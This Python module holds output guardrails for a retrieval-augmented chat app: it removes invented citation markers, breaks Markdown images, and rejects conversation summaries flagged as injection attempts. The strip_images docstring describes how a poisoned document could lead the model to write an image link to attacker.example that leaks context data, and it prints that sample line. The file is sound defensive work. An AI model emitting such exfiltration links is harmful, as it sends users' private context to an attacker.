import re
from data.src.guardrails.text_policy import contains_injection_attempt
from data.src.models.GenerationResponse import GenerationResponse
from data.src.models.CitedSource import CitedSource
from data.src.observability import get_logger, log_event

_logger = get_logger("guardrails.output")

# Matches a citation marker such as [1] or [12], plus any spaces/tabs before it,
# so removing a marker does not leave a dangling space ("... k=60 ." )
_CITATION_PATTERN = re.compile(r"[ \t]*\[(\d+)\]")

# A "!" at the very end of some text, optionally followed by citation markers. The next
# characters decide whether it opens an image, so rag.py must not flush past it.
#
# The markers matter because they may be about to be deleted: "! [9]" is shown as "!", and a
# following "[x](url)" would then sit right against it. Built from _CITATION_PATTERN so the two
# cannot disagree about what a marker is. \Z and not $, which also matches before a newline.
IMAGE_OPENER_IN_FLIGHT = re.compile(rf"!(?:{_CITATION_PATTERN.pattern})*\Z")


def validate_output(generation_response: GenerationResponse) -> GenerationResponse | None:
    response = _check_empty_response(generation_response)
    if response:
        return response

    # Sanitizer, not a validator: repairs the answer in place, never rejects it.
    _strip_unverified_citations(generation_response)

    # Also a sanitizer, and it must come second - see strip_images.
    _strip_images(generation_response)

    _observe_citation_presence(generation_response)

    response = _validate_relevance(generation_response.answer, generation_response.sources)
    if response:
        return response

    response = _check_safety(generation_response.answer)
    if response:
        return response

    return None

def _observe_citation_presence(response: GenerationResponse) -> None:
    """Neither a validator nor a sanitizer - a third contract: an OBSERVER.

    It changes nothing and rejects nothing. It exists because "the answer carries no citation
    markers at all" is the visible symptom of the model ignoring Rule 6 and answering from
    <history> instead of <context> - a fluent, confident, unattributable answer that looks
    completely fine on screen.

    That cannot be a rejection: an uncited answer may still be correct, and enforcing citation
    PRESENCE would mean discarding valid answers (recorded in PR-11's failure modes). So the
    only honest response is to make it countable. If this fires on most turns, Rule 6 is not
    working and the fix is the prompt, not the code.
    """
    if not response.answer or not response.sources:
        return

    if not _CITATION_PATTERN.search(response.answer):
        log_event(
            _logger,
            "citations.absent",
            sources_offered=len(response.sources),
            answer_chars=len(response.answer),
        )


def _check_empty_response(response: GenerationResponse) -> GenerationResponse | None:
    if not response.answer or not response.answer.strip():
        log_event(_logger, "guardrail.rejected", reason="EMPTY_RESPONSE")
        response.success = False
        response.reason="EMPTY_RESPONSE"
        response.message="The language model did not generate a valid response."
        return response

    return None

# Drops citation markers the model invented, keeping the answer itself intact.
# A wrong attribution is worse than a missing one, but both beat discarding a good answer.
#
# PR-12a split this into a pure function plus an adapter. Reason: the streaming path
# has no GenerationResponse yet when it needs to sanitize - it only has a string. Rather
# than duplicate the regex logic, the logic moved to a function that takes text and
# returns text, and the original signature became a thin wrapper over it.
# Same move as _format_documents in PR-10: if it doesn't need the object, don't take it.
def strip_unverified_citations(text: str | None, sources: list[CitedSource] | None) -> str | None:
    """Remove [n] markers whose label was never issued for this request.

    Pure: text in, text out. No framework types, no domain object, no I/O - so it is
    unit-testable with a plain assert and callable from both the streaming and the
    non-streaming path.

    Verification is deterministic set membership, not an LLM call. Citation *existence*
    is structurally checkable in code; citation *supportiveness* is judgment and stays
    in _validate_relevance.
    """
    if not text:
        return text

    valid_labels = {
        source.label
        for source in (sources or [])
    }

    invented: list[str] = []

    def _keep_verified(match: re.Match) -> str:
        cited_label = match.group(1)

        if cited_label in valid_labels:
            return match.group(0)

        invented.append(cited_label)
        return ""

    cleaned = _CITATION_PATTERN.sub(_keep_verified, text)

    # BLIND SPOT CLOSED (PR-14b). This sanitizer has been silently repairing invented markers
    # since PR-11c, and nobody could tell how often the model invents them. A sanitizer that
    # repairs without reporting is a quality sensor with no readout - the system gets quietly
    # better while the signal about the model gets thrown away.
    #
    # Note what is logged: which LABELS were invented, not the answer they appeared in.
    if invented:
        log_event(
            _logger,
            "citations.stripped",
            removed=len(invented),
            invented=invented,
            issued=sorted(valid_labels),
        )

    return cleaned


def _strip_unverified_citations(generation_response: GenerationResponse) -> None:
    """Adapter: applies the sanitizer to a GenerationResponse, in place.

    Exists so validate_output()'s call site is unchanged. Still a sanitizer, not a
    validator - it repairs and returns None, it never rejects.
    """
    generation_response.answer = strip_unverified_citations(
        generation_response.answer,
        generation_response.sources,
    )


def strip_images(text: str | None) -> str | None:
    """Break every "![" so that no Markdown image can be rendered.

    An image is an OUTBOUND REQUEST. The browser fetches its address as soon as the answer is
    drawn, with no click, so a poisoned document that gets the model to write
    ![x](https://attacker.example/?d=<something from the context>) has sent that data out.

    Pure: text in, text out. Every Markdown image form - inline, reference, shortcut - starts
    with "![", so breaking that pair covers all of them without parsing Markdown or URLs.

    A SPACE, NOT A LABEL. Replacing "![" with something like "[image removed] [" can be turned
    back into an image: "!![" becomes "![image removed] [", and an answer that also defines
    "[image removed]: https://..." has rebuilt one. "! [" cannot contain "![" whatever
    surrounds it. It also leaves code such as `vec![1, 2]` or `if (![1].includes(x))` valid.

    RUN THIS LAST. strip_unverified_citations DELETES text, and deleting can create the pair:
    "! [9][x](url)" is harmless until the invented [9] is removed, and is an image afterwards.
    """
    if not text:
        return text

    return text.replace("![", "! [")


def _strip_images(generation_response: GenerationResponse) -> None:
    """Adapter: applies strip_images to a GenerationResponse, in place, and reports it.

    The event lives here and not in strip_images because the streaming path calls that once
    per flush and then validate_output runs over the whole answer: logging in both places
    would count every image twice. An answer carrying an image is worth seeing in the trace -
    nothing in the prompt asks for one. The count is logged, never the address.
    """
    images = (generation_response.answer or "").count("![")

    generation_response.answer = strip_images(generation_response.answer)

    if images:
        log_event(_logger, "images.neutralised", images=images)


# --------------------------------------------------
# Conversation summary (PR-13)
# --------------------------------------------------
# The summary is model OUTPUT, which is why it is governed here rather than in
# input_guardrails. It is also the only piece of model output that OUTLIVES its request -
# it is injected into every later prompt - so it is the one thing worth checking twice.
#
# Kept as two functions with the two contracts this module already distinguishes:
#   sanitize_summary  repairs, always returns text
#   validate_summary  judges, returns a verdict
# rag.py sequences them: sanitize, then validate, then accept or keep the previous one.


def sanitize_summary(summary: str | None) -> str | None:
    """Strip citation markers from a summary, and break any image in it.

    Citation labels are REQUEST-scoped by design (PR-11b): [1] means whatever chunk was
    labelled 1 for one prompt. A summary outlives its request, so a marker that leaked
    into it would mean a different document on the next turn - silently wrong attribution,
    which is exactly the failure mode CitedSource's materialized mapping exists to prevent.

    Reuses _CITATION_PATTERN with no valid labels, i.e. remove every marker.

    Images are broken for the same reason as in an answer: the sidebar shows this text with
    st.caption, which renders Markdown.
    """
    if not summary:
        return summary

    return strip_images(_CITATION_PATTERN.sub("", summary))


def validate_summary(summary: str | None) -> bool:
    """Is this summary fit to inject into the next prompt?

    A verdict, not a repair - and note the consequence is the caller's to choose. rag.py
    responds to False by keeping the PREVIOUS summary rather than clearing memory: the
    conversation stops advancing instead of losing what it already knew.
    """
    if not summary or not summary.strip():
        log_event(_logger, "summary.rejected", reason="EMPTY_SUMMARY")
        return False

    # Same rule the input guardrail applies to the user, different consequence.
    if contains_injection_attempt(summary):
        log_event(
            _logger,
            "summary.rejected",
            reason="INJECTION_IN_SUMMARY",
            summary_chars=len(summary),
        )
        return False

    log_event(_logger, "summary.accepted", summary_chars=len(summary))
    return True


def _validate_relevance(response: str, sources: list[CitedSource]) -> GenerationResponse | None:
    #Helper LLM (future)
    return None

def _check_safety(query: str) -> GenerationResponse | None:
    #Helper LLM (future)
    return None
